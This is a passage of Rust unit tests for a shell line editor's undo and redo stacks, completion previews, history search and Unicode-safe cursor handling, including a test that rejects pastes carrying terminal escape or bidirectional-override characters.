                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, "echo ");
    }

    #[test]
    fn preview_navigation_preserves_undo_after_an_oversized_paste() {
        let (dir, mut editor, mut state, mut history) = vi_test_editor("echo ", 5);
        state.editing_mode = crate::environment::EditingMode::Emacs;
        editor.vi_mode = ViMode::Insert;
        for name in ["demo_a", "demo_b"] {
            std::fs::write(dir.path().join(name), "").unwrap();
        }
        let prefix = dir.path().join("demo_").display().to_string();
        editor.paste_command(format!("{prefix} {}", "x".repeat(MAX_EDIT_BYTES)));
        editor.cursor = 5 + prefix.len();

        for code in [KeyCode::Tab, KeyCode::Down, KeyCode::Tab, KeyCode::BackTab] {
            editor
                .handle_key(code.into(), &mut state, &mut history)
                .unwrap();
            assert!(editor.completion_menu.is_some());
            assert_eq!(editor.edits.undo.states.len(), 1);
        }
        editor
            .handle_key(KeyCode::Esc.into(), &mut state, &mut history)
            .unwrap();
        assert!(editor.completion_menu.is_none());
        editor
            .handle_key(
                KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!(editor.buffer, "echo ");
    }

    #[test]
    fn undo_discards_previews_and_only_restores_committed_completion_text() {
        // Complete the command itself so accepting a preview here cannot
        // teach the shared ranking database a preference for a git argument.
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("    checkout tail", 12);
        editor.vi_mode = ViMode::Insert;
        let undo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL);
        let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        editor
            .handle_key(KeyCode::Tab.into(), &mut state, &mut history)
            .unwrap();
        editor.handle_key(undo, &mut state, &mut history).unwrap();
        assert!(editor.completion_menu.is_none());
        assert_eq!((editor.buffer.as_str(), editor.cursor), ("    ch tail", 6));
        assert!(editor.edits.undo.states.is_empty());

        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        editor
            .handle_key(KeyCode::Tab.into(), &mut state, &mut history)
            .unwrap();
        editor
            .handle_key(KeyCode::Enter.into(), &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.buffer, "    cherry-pick  tail");
        editor.handle_key(undo, &mut state, &mut history).unwrap();
        assert_eq!((editor.buffer.as_str(), editor.cursor), ("    ch tail", 6));
        editor.handle_key(redo, &mut state, &mut history).unwrap();
        assert_eq!(editor.buffer, "    cherry-pick  tail");
    }

    #[test]
    fn panels_discard_completion_previews_without_changing_undo_or_redo() {
        use crate::environment::EditingMode;
        for panel in ['r', 'g'] {
            for mode in [EditingMode::Emacs, EditingMode::Vi] {
                let (_dir, mut editor, mut state, mut history) = vi_test_editor("git  tail", 4);
                editor.vi_mode = ViMode::Insert;
                state.editing_mode = mode;
                let undo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL);
                let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
                editor.paste_command("ch".into());
                editor.paste_command("e".into());
                editor.handle_key(undo, &mut state, &mut history).unwrap();

                editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
                editor.step_completion_menu(0);
                assert_eq!(editor.buffer, "git checkout tail");
                let open = KeyEvent::new(KeyCode::Char(panel), KeyModifiers::CONTROL);
                editor.handle_key(open, &mut state, &mut history).unwrap();
                assert!(editor.completion_menu.is_none());
                assert_eq!(editor.search_mode.is_some(), panel == 'r');
                assert_eq!(editor.workflow_mode.is_some(), panel == 'g');
                assert_eq!((editor.buffer.as_str(), editor.cursor), ("git ch tail", 6));
                editor
                    .handle_key(KeyCode::Esc.into(), &mut state, &mut history)
                    .unwrap();
                assert_eq!((editor.buffer.as_str(), editor.cursor), ("git ch tail", 6));

                editor.handle_key(redo, &mut state, &mut history).unwrap();
                assert_eq!(editor.buffer, "git che tail");
                for _ in 0..2 {
                    editor.handle_key(undo, &mut state, &mut history).unwrap();
                }
                assert_eq!((editor.buffer.as_str(), editor.cursor), ("git  tail", 4));
            }
        }
    }

    #[test]
    fn history_edits_do_not_overwrite_the_drafts_undo_or_redo_stack() {
        let (dir, mut editor, mut state, _) = vi_test_editor("echo ", 5);
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add("old");
        editor.vi_mode = ViMode::Insert;
        let undo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL);
        let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
        editor.paste_command("a".into());
        editor.paste_command("b".into());
        editor.handle_key(undo, &mut state, &mut history).unwrap();
        editor
            .handle_key(KeyCode::Up.into(), &mut state, &mut history)
            .unwrap();
        editor.handle_key(undo, &mut state, &mut history).unwrap();
        assert_eq!(editor.buffer, "old");
        editor.paste_command("!".into());
        editor.handle_key(undo, &mut state, &mut history).unwrap();
        assert_eq!(editor.buffer, "old");
        editor
            .handle_key(KeyCode::Down.into(), &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.buffer, "echo a");
        editor.handle_key(redo, &mut state, &mut history).unwrap();
        assert_eq!(editor.buffer, "echo ab");
        for _ in 0..2 {
            editor.handle_key(undo, &mut state, &mut history).unwrap();
        }
        assert_eq!(editor.buffer, "echo ");
    }

    #[test]
    fn readline_history_keys_restore_a_multiline_draft_its_caret_and_edit_stack() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let (dir, mut editor, mut state, _) = vi_test_editor("a\n雪", 2);
            editor.vi_mode = ViMode::Insert;
            state.editing_mode = mode;
            let mut history = History::new_for_test(10, dir.path().join("history"));
            history.add("first");
            history.add("second\nthird");
            let mut press = |key| {
                editor
                    .handle_key(
                        KeyEvent::new(KeyCode::Char(key), KeyModifiers::CONTROL),
                        &mut state,
                        &mut history,
                    )
                    .unwrap();
                (editor.buffer.clone(), editor.cursor)
            };
            assert_eq!(press('p').0, "second\nthird");
            assert_eq!(press('p').0, "first");
            assert_eq!(press('n').0, "second\nthird");
            assert_eq!(press('n'), ("a\n雪".into(), 2));
            assert_eq!(press('_'), ("a\n雪".into(), 2));
        }
    }

    #[test]
    fn prefix_history_pages_preserve_the_draft_caret_and_edit_stacks() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let prefix = "echo 雪\ne";
            let (dir, mut editor, mut state, _) = vi_test_editor(prefix, prefix.len());
            editor.vi_mode = ViMode::Insert;
            state.editing_mode = mode;
            let mut history = History::new_for_test(10, dir.path().join("history"));
            let old = "echo 雪\ne\u{301}cho old";
            let new = "echo 雪\nexit";
            for command in ["other", old, "echo 雪\nEcho", new, "test"] {
                history.add(command);
            }
            editor.paste_command("👍🏽".into());
            editor.paste_command("!".into());
            let undo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL);
            let redo = KeyEvent::new(KeyCode::Char('_'), KeyModifiers::ALT);
            let mut press = |key| {
                let action = editor.handle_key(key, &mut state, &mut history).unwrap();
                assert!(matches!(action, KeyAction::Continue));
                (editor.buffer.clone(), editor.cursor)
            };
            press(undo);
            press(KeyCode::Left.into());
            for (key, text) in [
                (KeyCode::PageUp, new),
                (KeyCode::PageUp, old),
                (KeyCode::PageUp, old), // no older match
                (KeyCode::PageDown, new),
            ] {
                assert_eq!(press(key.into()), (text.to_owned(), text.len()));
            }
            assert_eq!(
                press(KeyCode::PageDown.into()),
                (format!("{prefix}👍🏽"), prefix.len())
            );
            assert_eq!(press(redo).0, format!("{prefix}👍🏽!"));
            press(undo);
            assert_eq!(press(undo), (prefix.to_owned(), prefix.len()));
        }
    }

    #[test]
    fn prefix_history_uses_a_fresh_prefix_after_paste_and_plain_navigation() {
        let (dir, mut editor, mut state, _) = vi_test_editor("missing", 7);
        editor.vi_mode = ViMode::Insert;
        let mut history = History::new_for_test(10, dir.path().join("history"));
        for command in ["git status", "git diff", "git", "other"] {
            history.add(command);
        }
        let mut press = |editor: &mut Editor, key: KeyCode| {
            editor
                .handle_key(key.into(), &mut state, &mut history)
                .unwrap();
        };
        press(&mut editor, KeyCode::PageUp);
        assert_eq!(editor.buffer, "missing");
        assert!(editor.history_draft.is_none());
        press(&mut editor, KeyCode::Home);
        press(&mut editor, KeyCode::PageUp);
        assert_eq!(editor.buffer, "other");
        press(&mut editor, KeyCode::PageUp);
        assert_eq!(editor.buffer, "git");
        editor.paste_command(" s".into());
        press(&mut editor, KeyCode::PageUp);
        assert_eq!(editor.buffer, "git status");
        press(&mut editor, KeyCode::Down);
        assert_eq!(editor.buffer, "git diff");
        press(&mut editor, KeyCode::PageDown);
        assert_eq!(editor.buffer, "missing");
        assert_eq!(editor.cursor, 0);
    }

    #[test]
    fn paging_filtered_completions_previews_without_editing_the_draft() {
        use crate::environment::EditingMode;
        for mode in [EditingMode::Emacs, EditingMode::Vi] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor("git cx tail", 6);
            state.editing_mode = mode;
            editor.vi_mode = ViMode::Insert;
            editor.terminal_height = 6;
            let mut menu = menu_of(&["c0", "cx1", "cx2", "c3", "cx4", "cx5", "cx6"], "cx");
            menu.refilter(false);
            editor.completion_menu = Some(menu);
            for (key, item) in [
                (KeyCode::PageDown, "cx5"),
                (KeyCode::PageDown, "cx6"),
                (KeyCode::PageUp, "cx2"),
                (KeyCode::PageUp, "cx1"),
                (KeyCode::End, "cx6"),
                (KeyCode::Home, "cx1"),
            ] {
                editor
                    .handle_key(key.into(), &mut state, &mut history)
                    .unwrap();
                assert_eq!(editor.buffer, format!("git {item} tail"));
                assert_eq!(editor.cursor, 4 + item.len());
                assert!(editor.edits.undo.states.is_empty());
            }
            editor
                .handle_key(KeyCode::Esc.into(), &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.buffer, "git cx tail");
            // Escape also returns Vi to normal mode on the last typed character.
            assert_eq!(
                editor.cursor,
                if state.editing_mode == EditingMode::Vi {
                    5
                } else {
                    6
                }
            );
        }
    }

    #[test]
    fn readline_history_keys_scroll_the_open_completion_menu() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("git ch", 6);
        editor.vi_mode = ViMode::Insert;
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        for (key, expected) in [('n', "git cherry-pick"), ('p', "git checkout")] {
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char(key), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, expected);
            assert!(editor.edits.undo.states.is_empty());
        }
        editor.cancel_completion();
        assert_eq!(editor.buffer, "git ch");
    }

    #[test]
    fn readline_forward_and_transpose_preserve_clusters_and_stop_at_newlines() {
        for (line, at, result) in [
            ("e\u{301}界", "e\u{301}", "界e\u{301}"),
            ("a👍🏽b", "a👍", "👍🏽ab"),
            ("🇨🇦雪", "🇨🇦雪", "雪🇨🇦"),
            ("a\n雪", "a\n雪", "a\n雪"),
            ("a\n雪界", "a\n", "a\n雪界"),
            ("ab\n雪", "ab", "ba\n雪"),
            ("ab", "", "ab"),
            ("", "", ""),
        ] {
            let (_dir, mut editor, mut state, mut history) = vi_test_editor(line, at.len());
            editor.vi_mode = ViMode::Insert;
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char('t'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, result);
            assert_eq!(editor.grapheme_start_at_cursor(), editor.cursor);
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!((editor.buffer.as_str(), editor.cursor), (line, at.len()));
        }
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("👍🏽", 0);
        editor.vi_mode = ViMode::Insert;
        editor.ai_worker = None;
        editor.last_error_info = Some(("false".into(), "failed".into(), 1));
        editor.suggestion = Some(" tail".into());
        for _ in 0..2 {
            editor
                .handle_key(
                    KeyEvent::new(KeyCode::Char('f'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            assert_eq!(editor.buffer, "👍🏽");
            assert_eq!(editor.cursor, editor.buffer.len());
        }
        assert!(editor.edits.undo.states.is_empty());
    }

    #[test]
    fn argument_recall_cycles_before_the_suffix_as_one_undo_step() {
        let (dir, mut editor, mut state, _) = vi_test_editor("git ch tail", 6);
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add(r#"echo old\ name"#);
        history.add("echo '雪 a'");
        history.add("# skip this");
        editor.vi_mode = ViMode::Insert;
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        editor.step_completion_menu(0);
        let alt_dot = KeyEvent::new(KeyCode::Char('.'), KeyModifiers::ALT);
        for word in ["'雪 a'", r"old\ name", r"old\ name"] {
            editor
                .handle_key(alt_dot, &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.buffer, format!("git ch{word} tail"));
            assert_eq!(editor.cursor, 6 + word.len());
        }
        editor
            .handle_key(
                KeyEvent::new(KeyCode::Char('_'), KeyModifiers::CONTROL),
                &mut state,
                &mut history,
            )
            .unwrap();
        assert_eq!((editor.buffer.as_str(), editor.cursor), ("git ch tail", 6));
        editor
            .handle_key(alt_dot, &mut state, &mut history)
            .unwrap();
        editor.paste_command(" ".into());
        editor
            .handle_key(alt_dot, &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.buffer, "git ch'雪 a' '雪 a' tail");
    }

    #[test]
    fn vi_undo_redo_preserves_pending_replacements_and_normal_mode_cursor() {
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("a👍🏽", 1);
        state.editing_mode = crate::environment::EditingMode::Vi;
        for c in ['r', 'u'] {
            editor
                .handle_key(KeyCode::Char(c).into(), &mut state, &mut history)
                .unwrap();
        }
        assert_eq!(editor.buffer, "au");
        editor
            .handle_key(KeyCode::Char('u').into(), &mut state, &mut history)
            .unwrap();
        assert_eq!((editor.buffer.as_str(), editor.cursor), ("a👍🏽", 1));
        let redo = KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL);
        editor.handle_key(redo, &mut state, &mut history).unwrap();
        assert_eq!((editor.buffer.as_str(), editor.cursor), ("au", 1));
    }

    #[test]
    fn edit_stacks_bound_retained_bytes_and_drop_unreachable_states() {
        let mut edits = EditStack::default();
        for i in 0..MAX_EDIT_STEPS + 3 {
            edits.push(i.to_string(), 0);
        }
        assert_eq!(edits.states.len(), MAX_EDIT_STEPS);
        assert_eq!(edits.states.front().unwrap().0.as_str(), "3");
        edits.push("x".repeat(MAX_EDIT_BYTES), 1);
        assert_eq!(edits.states.len(), 1);
        assert_eq!(edits.bytes, MAX_EDIT_BYTES);
        edits.push("x".repeat(MAX_EDIT_BYTES + 1), 0);
        assert!(edits.pop().is_none());
        assert_eq!(edits.bytes, 0);
    }

    #[test]
    fn command_paste_restores_typed_prefix_and_normalizes_line_breaks() {
        let mut editor = Editor::new();
        editor.buffer = "git checkout tail".into();
        editor.cursor = "git checkout".len();
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        editor.paste_command("é\r\n雪\r👍🏽\n".into());
        assert_eq!(editor.buffer, "git ché\n雪\n👍🏽\n tail");
        assert_eq!(&editor.buffer[editor.cursor..], " tail");
        assert!(editor.completion_menu.is_none());
        assert!(editor.ai_error.is_none());
    }

    #[test]
    fn rejected_or_empty_paste_preserves_the_preview_and_caret() {
        let mut editor = Editor::new();
        editor.buffer = "git checkout".into();
        editor.cursor = editor.buffer.len();
        editor.completion_menu = Some(menu_of(&["checkout", "cherry-pick"], "ch"));
        for text in ["", "safe\r\nbad\x1b[31m", "safe\r\u{202e}", "tab\t"] {
            editor.paste_command(text.into());
            assert_eq!(editor.ai_error.is_some(), !text.is_empty());
            assert_eq!(editor.buffer, "git checkout");
            assert_eq!(editor.cursor, editor.buffer.len());
            assert!(editor.completion_menu.is_some());
        }
    }

    #[test]
    fn grapheme_vertical_motion_does_not_split_combining_or_emoji() {
        for cluster in ["e\u{301}", "👩🏽‍💻", "🇨🇳"] {
            let mut editor = Editor::new();
            editor.buffer = format!("x\n{cluster}z\nx");
            editor.cursor = 1;
            editor.move_cursor_down();
            assert_eq!(editor.cursor, 2 + cluster.len());
            editor.cursor = editor.buffer.len();
            editor.move_cursor_up();
            assert_eq!(editor.cursor, 2 + cluster.len());
        }
    }

    #[test]
    fn vi_home_and_change_word_respect_new_grapheme_boundaries() {
        // The decorated space is not ordinary indentation.
        let (_dir, mut editor, mut state, mut history) = vi_test_editor("   \u{301}x", 0);
        editor
            .handle_vi_key(KeyCode::Home.into(), &mut state, &mut history)
            .unwrap();
        assert_eq!(editor.cursor, 2);
        // Removing a word can pair the two previously separate regional
        // indicators. The following insertion must not split the new flag.
        editor.buffer = "🇨x 🇳".into();
        editor.cursor = "🇨".len();
        for c in ['c', 'w'] {
            editor
                .handle_vi_key(KeyCode::Char(c).into(), &mut state, &mut history)
                .unwrap();
        }
        assert_eq!(editor.buffer, "🇨🇳");
        assert_eq!(editor.cursor, 0);
    }

    #[test]
    fn history_search_pages_recent_commands_and_accepts_one_undoable_edit() {
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(32, dir.path().join("history"));
        for i in 0..25 {
            history.add(&format!("echo {i}"));
        }
        let mut state = ShellState::new(false);
        let mut editor = Editor::new();
        editor.terminal_height = 12;
        editor.terminal_width = 40;
        editor.buffer = "草稿".into();
        editor.cursor = "草".len();
        let search = KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL);
        editor.handle_key(search, &mut state, &mut history).unwrap();
        for (key, expected) in [
            (KeyCode::PageDown, 4),
            (KeyCode::End, 19),
            (KeyCode::PageDown, 19),
            (KeyCode::PageUp, 15),
            (KeyCode::Home, 0),
            (KeyCode::PageUp, 0),
            (KeyCode::Char('z'), 0),
            (KeyCode::End, 0),
            (KeyCode::Backspace, 0),
            (KeyCode::PageDown, 4),
        ] {
            editor
                .handle_key(key.into(), &mut state, &mut history)
                .unwrap();
            assert_eq!(editor.search_mode.as_ref().unwrap().selected, expected);
            assert_eq!(editor.buffer, "草稿");
        }
        let action = editor
            .handle_key(KeyCode::Enter.into(), &mut state, &mut history)
            .unwrap();
        assert!(matches!(action, KeyAction::Continue));
        assert_eq!(editor.buffer, "echo 20");
        editor.restore_edit(false, false);
        assert_eq!(editor.buffer, "草稿");
        assert_eq!(editor.cursor, "草".len());
    }

    #[test]
    fn search_word_erase_and_clear_refresh_without_editing_the_draft() {
        let (dir, mut editor, mut state, _) = vi_test_editor("draft", 2);
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add("echo path/雪");
        history.add("pwd");
        editor.search_mode = Some(SearchMode::open(&history));
        editor
            .search_mode
            .as_mut()
            .unwrap()
            .paste("echo path/👍🏽  ", &history);
        for (key, query, count) in [
            (
                KeyEvent::new(KeyCode::Char('w'), KeyModifiers::CONTROL),
                "echo path/",
                1,
            ),
            (
                KeyEvent::new(KeyCode::Backspace, KeyModifiers::ALT),
                "echo ",
                1,
            ),
            (
                KeyEvent::new(KeyCode::Char('u'), KeyModifiers::CONTROL),
                "",
                2,
            ),
            (
                KeyEvent::new(KeyCode::Char('w'), KeyModifiers::CONTROL),
                "",
                2,
            ),
        ] {
            editor.handle_key(key, &mut state, &mut history).unwrap();
            let panel = editor.search_mode.as_ref().unwrap();
            assert_eq!(panel.query, query);
            assert_eq!(panel.rich_results.len(), count);
            assert_eq!(panel.selected, 0);
            assert_eq!((editor.buffer.as_str(), editor.cursor), ("draft", 2));
            assert!(editor.edits.undo.states.is_empty());
        }
    }

    #[test]
    fn history_search_edits_in_place_without_accepting_or_modifying_the_draft() {
        let (dir, mut editor, mut state, _) = vi_test_editor("draft", 2);
        let mut history = History::new_for_test(8, dir.path().join("history"));
        history.add("echo path/雪");
        history.add("echo path/雪山");
        let ctrl = |c| KeyEvent::new(KeyCode::Char(c), KeyModifiers::CONTROL);
        editor.search_mode = Some(SearchMode::open(&history));
        editor
            .search_mode
            .as_mut()
            .unwrap()
            .paste("path/雪", &history);
        for key in [
            KeyCode::Down.into(),
            KeyCode::Left.into(),
            ctrl('a'),
            ctrl('f'),
            ctrl('e'),
            ctrl('b'),
        ] {
            editor.handle_key(key, &mut state, &mut history).unwrap();
            assert_eq!(editor.search_mode.as_ref().unwrap().selected, 1);
        }
        let panel = editor.search_mode.as_mut().unwrap();
        assert_eq!(panel.cursor, "path/".len());
        panel.paste("bad/", &history);
        assert_eq!(panel.query, "path/bad/雪");
        assert!(panel.rich_results.is_empty());
        for (key, query, before) in [
            (ctrl('w'), "path/雪", "path/"),
            (KeyCode::Right.into(), "path/雪", "path/雪"),
            (ctrl('d'), "path/雪", "path/雪"),
            (KeyCode::Left.into(), "path/雪", "path/"),
            (KeyCode::Char('x').into(), "path/x雪", "path/x"),
            (KeyCode::Backspace.into(), "path/雪", "path/"),
            (ctrl('k'), "path/", "path/"),
            (ctrl('a'), "path/", ""),
            (KeyCode::Delete.into(), "ath/", ""),
            (ctrl('d'), "th/", ""),
            (ctrl('u'), "", ""),
        ] {
            editor.handle_key(key, &mut state, &mut history).unwrap();
            let panel = editor.search_mode.as_ref().unwrap();
            assert_eq!(panel.query, query);
            assert_eq!(&panel.query[..panel.cursor], before);
            assert_eq!(panel.selected, 0);
            if !query.is_empty() {
                assert_eq!(panel.rich_results, history.search_fuzzy_rich(query));
            }
            assert_eq!((editor.buffer.as_str(), editor.cursor), ("draft", 2));
            assert!(editor.edits.undo.states.is_empty());
        }
    }

    #[test]
    fn history_search_edits_keep_joined_graphemes_whole() {
        let (_dir, mut editor, _, history) = vi_test_editor("draft", 2);
        for cluster in ["e\u{301}", "👍🏽", "🇨🇳", "ﾊﾟ"] {
            editor.search_mode = Some(SearchMode::open(&history));
            let panel = editor.search_mode.as_mut().unwrap();
            panel.paste(&format!("a{cluster}z"), &history);
            for key in [
                KeyCode::Left,
                KeyCode::Left,
                KeyCode::Right,
                KeyCode::Backspace,
            ] {
                editor.handle_search_key(key.into(), &history).unwrap();
            }
            let panel = editor.search_mode.as_ref().unwrap();
            assert_eq!((panel.query.as_str(), panel.cursor), ("az", 1));
        }
        let mut panel = SearchMode::open(&history);
        panel.paste("🇨x🇳!", &history);
        panel.replace("🇨".len().."🇨x".len(), "", &history);
        assert_eq!(panel.cursor, "🇨🇳".len());
        assert_eq!(panel.left(), 0);
        panel.replace(0..panel.cursor, "\u{301}", &history);
        panel.cursor = 0;
        panel.paste("a", &history);
        assert_eq!(
            (panel.query.as_str(), panel.cursor),
            ("a\u{301}!", "a\u{301}".len())
        );
    }

    #[test]
    fn history_search_window_tracks_the_caret_in_display_columns() {
        let query = "abcdef雪👍🏽e\u{301}";
        assert_eq!(history_query_window(query, 0, 4), ("abc…".into(), 0));
        assert_eq!(history_query_window(query, 6, 6), ("…ef雪…".into(), 3));
        for (offset, _) in query.grapheme_indices(true) {
            for budget in 0..=16 {
                let (display, caret) = history_query_window(query, offset, budget);
                let width = display_width_raw(&display);
                assert!(caret <= width && width <= budget);
                if budget >= display_width_raw(query) {
                    assert_eq!(display, query);
                    assert_eq!(caret, display_width_raw(&query[..offset]));
                }
            }
        }
    }

    #[test]
    fn history_search_short_terminals_keep_the_query_and_decline_hidden_results() {
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add("echo 👍🏽");
        history.add("echo 雪");
        let mut state = ShellState::new(false);
        for (cols, rows, visible) in [(40, 1, false), (4, 8, false), (5, 2, true), (40, 2, true)] {
            let mut editor = Editor::new();
            editor.buffer = "draft".into();
            editor.terminal_width = cols;
            editor.terminal_height = rows;
            editor.search_mode = Some(SearchMode::open(&history));
            let mut bytes = Vec::new();
            editor
                .repaint_with_options(&mut state, false, false, &mut bytes)
                .unwrap();
            let painted = String::from_utf8(bytes).unwrap();
            assert_eq!(painted.contains("▸ "), visible);
            assert!(editor.last_rendered_lines < rows);
            editor
                .handle_search_key(KeyCode::Enter.into(), &history)
                .unwrap();
            assert_eq!(editor.buffer, if visible { "echo 雪" } else { "draft" });
        }
    }

    #[test]
    fn history_search_shows_the_query_tail_without_splitting_graphemes() {
        assert_eq!(history_query_tail("cargo", 5), ("cargo".into(), 5));
        assert_eq!(history_query_tail("cargo", 4), ("…rgo".into(), 4));
        assert_eq!(
            history_query_tail("雪👍🏽e\u{301}", 4),
            ("…👍🏽e\u{301}".into(), 4)
        );
        assert_eq!(history_query_tail("雪👍🏽", 1), ("…".into(), 1));
        assert_eq!(history_query_tail("雪", 0), (String::new(), 0));
    }

    #[test]
    fn history_search_cancel_keeps_the_multiline_draft_and_caret() {
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(100, dir.path().join("history"));
        history.add("echo 中文");
        history.add("echo 你好");
        let mut editor = Editor::new();
        let mut state = ShellState::new(false);
        let draft = "echo 草稿\nsecond";
        editor.buffer = draft.into();
        editor.cursor = "echo 草".len();
        for last in [KeyCode::Esc, KeyCode::Enter] {
            editor
                .handle_emacs_key(
                    KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL),
                    &mut state,
                    &mut history,
                )
                .unwrap();
            for key in [KeyCode::Char('e'), KeyCode::Down] {
                editor.handle_search_key(key.into(), &history).unwrap();
            }
            if last == KeyCode::Enter {
                editor
                    .handle_search_key(KeyCode::Char('z').into(), &history)
                    .unwrap();
            }
            editor.handle_search_key(last.into(), &history).unwrap();
            assert_eq!(editor.buffer, draft);
            assert_eq!(editor.cursor, "echo 草".len());
            assert!(editor.search_mode.is_none());
        }
    }

    #[test]
    fn history_search_paste_filters_only_the_query_and_preserves_vi_caret() {
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(10, dir.path().join("history"));
        history.add("echo 👍🏽");
        let mut state = ShellState::new(false);
        let mut editor = Editor::new();
        editor.vi_mode = ViMode::Normal;
        editor.buffer = "draft".into();
        editor
            .handle_vi_key(KeyCode::Char('/').into(), &mut state, &mut history)
            .unwrap();
        let search = editor.search_mode.as_mut().unwrap();
        search.paste("echo 👍🏽", &history);
        search.paste("\nsecond", &history);
        search.paste("\x1b[31m", &history);
        assert_eq!(search.query, "echo 👍🏽");
        assert_eq!(search.rich_results.len(), 1);
        editor
            .handle_search_key(KeyCode::Backspace.into(), &history)
            .unwrap();
        assert_eq!(editor.search_mode.as_ref().unwrap().query, "echo ");
        assert_eq!(editor.buffer, "draft");
        editor
            .handle_search_key(KeyCode::Enter.into(), &history)
            .unwrap();
        assert_eq!(editor.buffer, "echo 👍🏽");
        assert_eq!(editor.cursor, "echo ".len());
    }

    #[test]
    fn history_search_scrolls_to_the_selected_match_and_accepts_it() {
        let dir = tempfile::tempdir().unwrap();
        let mut history = History::new_for_test(100, dir.path().join("history"));
        for i in 0..12 {
            history.add(&format!("印{i:02}"));
        }
        let mut state = ShellState::new(false);
        let mut editor = Editor::new();
        editor.terminal_height = 12;
        editor.terminal_width = 40;
        editor
            .handle_emacs_key(
                KeyEvent::new(KeyCode::Char('r'), KeyModifiers::CONTROL),
                &mut state,
                &mut history,
            )
            .unwrap();
        editor
            .handle_search_key(KeyCode::Char('印').into(), &history)
            .unwrap();
        for _ in 0..11 {
            editor
                .handle_search_key(KeyCode::Down.into(), &history)
                .unwrap();
        }
        let mut bytes = Vec::new();
        editor
            .repaint_with_options(&mut state, false, false, &mut bytes)
            .unwrap();
        let painted = String::from_utf8(bytes).unwrap();
        assert!(painted.contains("▸ "), "{painted:?}");
        let caret = display_width(" SEARCH [12/12] ❯ 印") + 1;
        assert!(painted.ends_with(&format!("\x1b[{caret}G")), "{painted:?}");
        editor
            .handle_search_key(KeyCode::Enter.into(), &history)
            .unwrap();
        assert_eq!(editor.buffer, "印00");
        assert_eq!(editor.cursor, editor.buffer.len());
    }

    #[test]
    fn auxiliary_backspace_removes_one_whole_grapheme() {
        let state = ShellState::new(false);
        for cluster in ["e\u{301}", "👍🏽", "🇨🇳", "ﾊﾟ"] {
            let mut editor = Editor::new();
            editor.open_workflow(&state);
            editor.handle_workflow_paste(&format!("x{cluster}"), &state);
            editor.handle_workflow_search_key(KeyCode::Backspace.into(), &state);
            assert_eq!(editor.workflow_mode.as_ref().unwrap().query, "x");

            let parameter = workflows::WorkflowParam {
                name: "name".into(),
                default: None,
                description: None,
                suggestions: vec![],
            };
            editor.workflow_mode = Some(workflow_mode_with(
                test_workflow("echo {{name}}", vec![parameter]),
                "",
                0,
                None,
            ));
            editor.handle_workflow_search_key(KeyCode::Enter.into(), &state);
            editor.handle_workflow_paste(&format!("x{cluster}"), &state);
            editor.handle_workflow_parameter_key(KeyCode::Backspace.into());
            let session = editor
                .workflow_mode
                .as_ref()
                .unwrap()
                .session
                .as_ref()
                .unwrap();
            assert_eq!(session.current_value(), Some("x"));

            editor.buffer = "git xyz".into();
            editor.cursor = editor.buffer.len();
            editor.completion_menu = Some(menu_of(&["xyz"], &format!("x{cluster}")));
            editor.narrow_completion_menu(KeyCode::Backspace);
            assert_eq!(editor.completion_menu.as_ref().unwrap().original_word, "x");
        }
    }

    #[test]
    fn emoji_modifier_width_matches_vertical_motion_and_menu_truncation() {
        let mut editor = Editor::new();
        editor.buffer = "👍🏽x\nabcdef".into();
        editor.cursor = "👍🏽".len();
        editor.move_cursor_down();
        assert_eq!(editor.cursor, "👍🏽x\nab".len());
        editor.move_cursor_up();
        assert_eq!(editor.cursor, "👍🏽".len());
        assert_eq!(display_width("\x1b[33m👍🏽\x1b[0m"), 2);
        assert_eq!(history_panel_text("👍🏽xx", 3), ("👍🏽…".into(), 3));
        assert_eq!(history_panel_text("aﾊﾟx", 3), ("a…".into(), 2));
